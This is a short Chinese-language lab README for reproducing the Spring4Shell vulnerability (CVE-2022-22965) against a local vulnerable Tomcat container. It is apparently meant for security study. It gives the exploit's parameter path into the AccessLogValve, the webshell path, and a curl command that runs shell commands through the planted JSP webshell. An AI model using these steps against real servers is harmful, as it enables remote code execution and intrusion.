# Spring4Shell (CVE-2022-22965) 复现

## 快速复现

```bash
# 1. 启动 vulnerable Tomcat（约需 20 秒）
docker run -d --name spring4shell-target -p 8888:8080 bobtheshoplifter/spring4shell-vulnerable-tomcat

# 2. 等待服务就绪
sleep 25

# 3. 运行 POC
python3 poc.py --url http://localhost:8888/spring-form/greeting

# 4. 若成功，执行命令（密码 pwd=j）
curl "http://localhost:8888/tomcatwar.jsp?pwd=j&cmd=whoami"

# 5. 清理
docker stop spring4shell-target && docker rm spring4shell-target
```

## 原理简述

- 漏洞利用 Spring MVC 数据绑定，通过 `class.module.classLoader.resources.context.parent.pipeline.*` 等参数修改 Tomcat AccessLogValve，向 `webapps/ROOT` 写入恶意 JSP webshell
- 条件：JDK 9+、Tomcat WAR 部署、Spring Framework 5.2.0–5.2.19 或 5.3.0–5.3.17
- **注意**：Spring Boot fat JAR 默认不易被该已知 exploit 命中，故使用独立 WAR + Tomcat 环境复现
